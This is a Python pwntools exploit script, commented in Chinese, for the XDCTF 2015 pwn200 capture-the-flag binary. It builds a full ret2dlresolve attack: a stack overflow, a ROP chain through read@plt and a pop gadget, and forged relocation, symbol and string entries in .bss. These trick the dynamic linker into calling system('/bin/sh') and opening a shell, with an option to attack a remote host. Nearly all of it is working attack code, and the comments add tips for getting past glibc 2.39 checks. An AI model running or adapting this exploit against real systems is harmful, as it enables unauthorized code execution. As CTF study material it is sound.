#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2dlresolve（手工构造版）—— XDCTF 2015 pwn200 / 32 位 / Partial RELRO

赛题条件：
    32 位动态链接、Partial RELRO（.dynamic/.got 可写）、NX、无 Canary、无 PIE；
    导入了 setbuf / read / strlen / write / __libc_start_main，但没有 system 与 "/bin/sh"。
    本题故意不借助 write 泄露 libc，而是演示不依赖目标 libc 版本的单阶段 ret2dlresolve。

机制：
    .plt[0] 会把 reloc_index 压栈并跳到 _dl_runtime_resolve，
    后者按 reloc_index 在 .rel.plt 中取重定位项，按 r_info>>8 取 .dynsym 符号，
    按 st_name 在 .dynstr 中取符号名，查表后把真实地址写回 GOT 并调用。
    三张表都可读，于是把“伪造项”写进可写的 .bss，让索引都指向伪造项，
    即可让解析器把 "system" 解析出来。

Ubuntu 24.04 / glibc 2.39 下的两个坑（本题踩坑实录）：
    1) _dl_fixup 会读 DT_VERSYM 指向的 versym[sym_index] 做版本检查。
       伪造的 sym_index 很大，会越界读到随机内存并解引用 l_versions[ndx] 而崩溃。
       解决：挑选 sym_index，使 versym 数组越界读取的位置落在只读段之后的
       零填充页（值 0 -> ndx=0 -> l_versions[0].hash==0 -> version=NULL）。
    2) 直接把 plt0 放在 read 的返回地址上时，栈顶是 read 的参数而不是 reloc_index。
       需要先用 pop4 类 gadget 把 read 的三个参数弹掉，再 ret 到 plt0。

Payload：
    padding(112) + read@plt + pop4;ret + 0 + WORK + 0xB00 + 0
                 + plt0 + reloc_index + fake_ret + "/bin/sh"

运行前提：python3 + pwntools；32 位运行库。
用法：python3 exp_manual.py
"""
from pathlib import Path
import os
import struct
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "main_partial_relro_32"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112
POP4 = 0x08048648          # pop ebx; pop esi; pop edi; pop ebp; ret
WORK = 0x0804A100          # 可写页中的一个空白区域
BLOB_LEN = 0xB00           # 必须覆盖到 fake_sym(0x804aa6c)，由 read(0, WORK, BLOB_LEN) 读入


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    jmprel = elf.get_section_by_name(".rel.plt").header.sh_addr
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    dynstr = elf.get_section_by_name(".dynstr").header.sh_addr
    versym = elf.get_section_by_name(".gnu.version").header.sh_addr
    plt0 = elf.get_section_by_name(".plt").header.sh_addr
    read_plt = elf.plt["read"]
    log.info(f"JMPREL={hex(jmprel)} DYNSYM={hex(dynsym)} DYNSTR={hex(dynstr)} VERSYM={hex(versym)} plt0={hex(plt0)}")

    # ---- 挑选 sym_index：保证 (a) 伪造符号落在可写页内；(b) versym 越界读到 0 ----
    sym_index = None
    for k in range(650, 700):
        fake_sym = dynsym + 16 * k
        if not (WORK + 0x300 <= fake_sym < WORK + BLOB_LEN - 16):
            continue
        raw = elf.read(versym + 2 * k, 2).ljust(2, b"\x00")
        if struct.unpack("<H", raw)[0] & 0x7FFF == 0:
            sym_index = k
            break
    if sym_index is None:
        log.failure("没有找到可用的 sym_index，请调整 WORK/扫描范围")
        sys.exit(1)
    fake_sym = dynsym + 16 * sym_index

    fake_reloc = WORK + 4                     # 与 JMPREL 同余（mod 8）
    fake_str = WORK + 0x100                   # "system"
    bin_sh = WORK + 0x200                     # "/bin/sh"
    assert (fake_reloc - jmprel) % 8 == 0
    assert (fake_sym - dynsym) % 16 == 0

    reloc_index = (fake_reloc - jmprel) & 0xFFFFFFFF
    st_name = (fake_str - dynstr) & 0xFFFFFFFF
    log.info(f"sym_index={sym_index} fake_sym={hex(fake_sym)} reloc_index={hex(reloc_index)} st_name={hex(st_name)}")

    # ---- 伪造 ELF 结构 ----
    blob = bytearray(BLOB_LEN)
    # Elf32_Rel { r_offset, r_info = (sym_index<<8) | R_386_JMP_SLOT(7) }
    struct.pack_into("<II", blob, fake_reloc - WORK, WORK + 0x400, (sym_index << 8) | 7)
    # Elf32_Sym { st_name, st_value, st_size, st_info=0x12, st_other=0, st_shndx=0 }
    struct.pack_into("<IIIBBH", blob, fake_sym - WORK, st_name, 0, 0, 0x12, 0, 0)
    blob[fake_str - WORK: fake_str - WORK + 7] = b"system\x00"
    blob[bin_sh - WORK: bin_sh - WORK + 8] = b"/bin/sh\x00"

    payload = flat(
        b"A" * OFFSET,
        read_plt,     # 先 read(0, WORK, 0xB00)，把伪造结构写进 .bss
        POP4,         # 用 pop4 弹掉 read 的三个参数，使栈顶正好是 reloc_index
        0, WORK, BLOB_LEN, 0,
        plt0,         # 进入 .plt[0] -> _dl_runtime_resolve
        reloc_index,
        0xDEADBEEF,   # system 的假返回地址
        bin_sh,       # system 的参数
    )
    assert b"\n" not in payload

    io = start()
    io.recvuntil(b"Welcome to XDCTF2015~!")
    io.recvline()
    io.sendline(payload)
    time.sleep(0.3)        # 等第一轮 read(0, buf, 256) 返回后再发送第二段伪造表
    io.send(bytes(blob))
    get_shell(io)


if __name__ == "__main__":
    main()
